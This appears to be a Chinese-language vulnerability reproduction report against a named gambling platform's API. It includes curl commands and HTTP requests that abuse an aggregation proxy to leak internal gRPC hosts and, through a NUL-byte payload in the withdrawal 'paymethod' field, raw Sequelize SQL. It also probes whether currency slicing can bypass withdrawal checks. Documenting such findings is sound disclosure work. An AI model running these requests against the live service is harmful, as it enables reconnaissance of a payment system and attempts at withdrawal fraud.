# flex.ego.games /system/aggr：内部 gRPC 元数据 + Sequelize 原始 SQL 双泄露

> 环境占位：`T=https://<target>`。`/system/aggr?q=<route>` 是站内 BFF 的「聚合代理」——把 q 当成上游路由名转发，并把上游异常**原样**返回。

## 一、前置条件

1. 一个**自助注册**的普通账号（fast_registration），profile 需补全；拿到 Bearer JWT。
2. 固定头：`x-origin: https://ego.games`、`x-tz: -60`、`Content-Type: application/json`。
3. `--noproxy '*'` / `ProxyHandler({})` 强制直连（代理会污染响应形态）；串行 ≥4s（更快会触发风控/断流）。
4. 只打**同后端 API 主机** `flex.<domain>`，不要打主站前端域（会假阴性）。

## 二、复现步骤

### 1) gRPC 元数据泄露（主判据）

```bash
T=https://flex.ego.games; TK='<Bearer JWT>'
C=(-sS --noproxy '*' -H "Authorization: Bearer $TK" -H 'x-origin: https://ego.games' -H 'x-tz: -60' -H 'Content-Type: application/json')

curl "${C[@]}" -o /tmp/aggr1.body -w '%{http_code} %{size_download}\n' \
  -X POST "$T/system/aggr?q=/user/bonus/wheel/spin" --data '{"main_benefit_id":1}'
# 期望：4xx/5xx 错误体里含
#   service: Wheel | method: Spin | host: grpc-int.whitelabels.tech:50051
#   content-type: application/grpc+proto
```

### 2) 负控（必做，排除兜底页）

```bash
curl "${C[@]}" -o /tmp/aggr2.body -w '%{http_code} %{size_download}\n' \
  -X POST "$T/system/aggr?q=/zzzq" --data '{}'
# 期望：46B  {"error":{"code":404,"message":"Not found"}}  ← 与上面完全不同的形状，证明通道路由真实存在
```

### 3) SQL 泄露（第二判据：NUL 截断 + 字面量插值）

```bash
# 3a) 常规通道：被包装成通用 500
curl "${C[@]}" -o /tmp/w1.body -w '%{http_code} %{size_download}\n' \
  -X POST "$T/en-ie/user/wallet/withdraw" \
  --data '{"amount":20,"currency":"EUR","paymethod":"mifinity\u0000","account":"IE29AIBK93115212345678"}'
# 期望：200 / 82B
# {"error":{"code":500,"message":"query parameter validationTE_ERROR: unrecognized token: \"'mifinity\""}}

# 3b) 同一请求改走 aggr → 未包装的 SequelizeDatabaseError
curl "${C[@]}" -o /tmp/w2.body -w '%{http_code} %{size_download}\n' \
  -X POST "$T/system/aggr?q=/en-ie/user/wallet/withdraw" \
  --data '{"amount":20,"currency":"EUR","paymethod":"mifinity\u0000","account":"IE29AIBK93115212345678"}'
# 期望：body 含完整 SQL：
# SELECT PayMethod.{method_id,payment_id,type,currency_code,min,max,default,range,term,vendor},
#        Payment.{payment_id,dep_allow}
#   FROM PayMethod LEFT OUTER JOIN Payment ON PayMethod.payment_id=Payment.payment_id
#  WHERE PayMethod.vendor='mifinity\u0000' AND PayMethod.type='withdraw'
#    AND PayMethod.currency_code='EUR' LIMIT 1;   parameters: {}
```

判据三条：
- `parameters:{}` 且 SQL 里出现**原样字符串** `'mifinity\0'` → 字面量拼接，不是参数化（注入面线索，非注入证明）；
- 报错类名为 `SequelizeDatabaseError` → ORM 层异常未包装；
- `paymethod` 的 NUL（`\u0000`，JSON 里必须是真实 NUL 而非字面 `\\u0000`）导致引号截断，是稳定复现的关键。

### 4) 零副作用核对

```bash
# 同账号余额/流水前后对比（响应 163B、md5 a2304e4221fca132 为本次基线）
curl "${C[@]}" "$T/en-ie/user/wallet" -o /tmp/bal_before.json
# …执行上面 3a/3b…
curl "${C[@]}" "$T/en-ie/user/wallet" -o /tmp/bal_after.json
md5sum /tmp/bal_before.json /tmp/bal_after.json   # 应完全一致
```

## 三、判据速记

| 观察 | 含义 |
|---|---|
| 错误体含 `service/method/host:50051/content-type: application/grpc+proto` | 内部 gRPC 拓扑与协议元数据直出 |
| `q=/zzzq` → 46B 404 | 聚合通道路由真实存在（负控成立） |
| `SequelizeDatabaseError` + 完整 SELECT + `parameters:{}` | ORM 原始异常 + 字面量拼接 SQL 直出 |
| vendor 值只剩 `'mifinity` | NUL 截断字符串，是本次触发的具体手法 |
| 余额响应前后 md5 相同 | 无状态改动，纯信息泄露 |

## 四、失败常见原因

1. **缺 `x-origin` / `x-tz`** → 直接被门挡成通用错误，看不到上游异常。
2. **走了代理** → 响应被改写或截断；必须 `--noproxy '*'`。
3. **q 参数写成完整 URL 或带 query** → 路由匹配失败，回 404 兜底；`q` 只放路由路径。
4. **NUL 写成字面量 `\\u0000`（6 个字符）** → 不触发截断，SQL 正常；必须是真实 0x00 字节。
5. **并发/高频** → 触发限流，返回统一风控文案，容易误判为「不可复现」；串行 ≥4s。
6. **拿主站前端域当 API 域** → SPA 404，假阴性。

## 五、影响与关联

- 泄露：内部 gRPC 服务名/方法名/内网主机端口、Sequelize 模型对应的表名与字段清单、SQL 拼接方式（字面量插值）。
- 边界：本条只证明**信息泄露**；`paymethod` 的字面量插值是否可注入需另做布尔/时间差分验证，不要把「报错里出现自己的字符串」当成注入成功。
- 关联：kb#1023 / kb#695 / kb#509（同类内部拓扑泄露，不同产品）；finding#253/#304 的 withdraw 侧新落点。

## 六、币种切片增证与「不可导向提现绕过」边界（finding#1256 增量）

### 6.1 币种字面量由账号派生 —— 非硬编码，请求体 currency 不进 SQL

账号甲注册币种 BRL（/br 分片），但请求体仍写 `currency=EUR`：

```
POST /system/aggr HTTP/1.1
Host: flex.ego.games
Authorization: Bearer <BRL 账号的 JWT>
Content-Type: application/json
x-origin: https://ego.games
x-tz: -60

{"q":["/user/wallet/withdraw?amount=20&currency=EUR&paymethod=mifinity%00&account=IE29AIBK93115212345678"]}
```

→ 200 / 2015B，元素 0 为未包装 `SequelizeDatabaseError`，SQL 关键段：

```
... FROM `PayMethod` AS `PayMethod`
    LEFT OUTER JOIN `Payment` AS `Payment`
      ON `PayMethod`.`payment_id`=`Payment`.`payment_id`
 WHERE `PayMethod`.`vendor` = 'mifinity '
   AND `PayMethod`.`type` = 'withdraw'
   AND `PayMethod`.`currency_code` = 'BRL' LIMIT 1;
```

判据：
- **15 列结构一次性可读**：PayMethod 13 列（method_id / payment_id / type / currency_code / min / max / default / range / term / vendor 等）+ Payment 2 列（payment_id / dep_allow）。
- `currency_code` 字面量 = **调用者账号注册币种**；同格换 EUR 账号则恒 `'EUR'` ⇒ 非硬编码。
- 请求体 `currency` **不参与 SQL** ⇒ 想换币种切片只能换账号，改 body 无效。
- 同批 control（同一请求但 paymethod 不带 NUL）回 `1000135` / 67B / md5 `f1dd65a7`，排除批次错位/缓存。

### 6.2 直连信道复现（NUL 是唯一稳定触发点）

```
POST /en-ie/user/wallet/withdraw
{"amount":20,"currency":"EUR","paymethod":"mifinity\u0000","account":"IE29AIBK93115212345678"}
→ 200 / 82B
{"error":{"code":500,"message":"query parameter validationTE_ERROR: unrecognized token: \"'mifinity\""}}
```

引号类载荷已被 quote-doubling 封死；`\u0000`（真实 0x00）才截断字面量。

### 6.3 不可利用性（关键判据，别把它当绕过）

| 币种切片 | 观察 |
|---|---|
| BRL 账号 /en-ie 14 格矩阵：mifinity@20/@1、bilderlings_sepa_eur@20/@1、pix、ebp_pix、coinspaid_brl、payretailers、dlocal、astropay、coinspaid_btc、corefy_iframe、zzz_notexist、mifinity 复投 | **14/14 全 1000135** —— 该币种在 withdraw 侧 PayMethod 表无任何行（含巴西本地通道名） |
| USD 账号 `coinspaid_usdt` @20 USD | **1000137**，`extra.vars={"amount":50,"currency":"USD"}`（EUR 基线该码恒 `{"amount":20,"currency":"EUR"}`）⇒ 真的命中另一条 USD 行，min 由 20 抬到 50，**已穿过白名单进入金额层** |
| USD 账号 `coinspaid_usdt` @50 / @100 USD | 均 `{"type":"API","message":"KYC is required","errorCode":8903,"httpCode":400}` ⇒ 越过 min 直接落 KYC，无 5000004、无订单号、无真实建单 |
| 零漂移 | 两账号 balance 均 200/163B，md5 与基线逐字节相同；finance(type:withdraw, 2026 全年) 均 `{"page":1,"total":0,"result":[]}` |

结论：币种轴**可控但无收益**（该币种无行 → 1000135；有行 → 同挂 KYC），与「白名单 → 金额 → KYC」的闸门顺序一致，**该维度不导向提现绕过**。

### 6.4 证伪条件

① BRL 账号的 NUL 格不再回吐 `currency_code='BRL'`（恒 `'EUR'` 或固定值）；或 ② USD 账号 `coinspaid_usdt` 不再出现 1000137 且 vars 币种不为 USD；或 ③ 该 USD 行在 amount=50 时不再回 8903 而出现 5000004 / 真实建单 → 则本节结论失效。

### 6.5 未测项（如实，非阴性）

USD 账号 /en-ie、BRL 账号 /br 两个 NUL 格因连接层 `SSLEOFError` 未取到（后者 /br/paysystem/get 本身回 500 `no such column: placeholder`，分片构建坏）。「USD 账号也吐 'USD'」仅有 1000137 的行为侧旁证，未直证。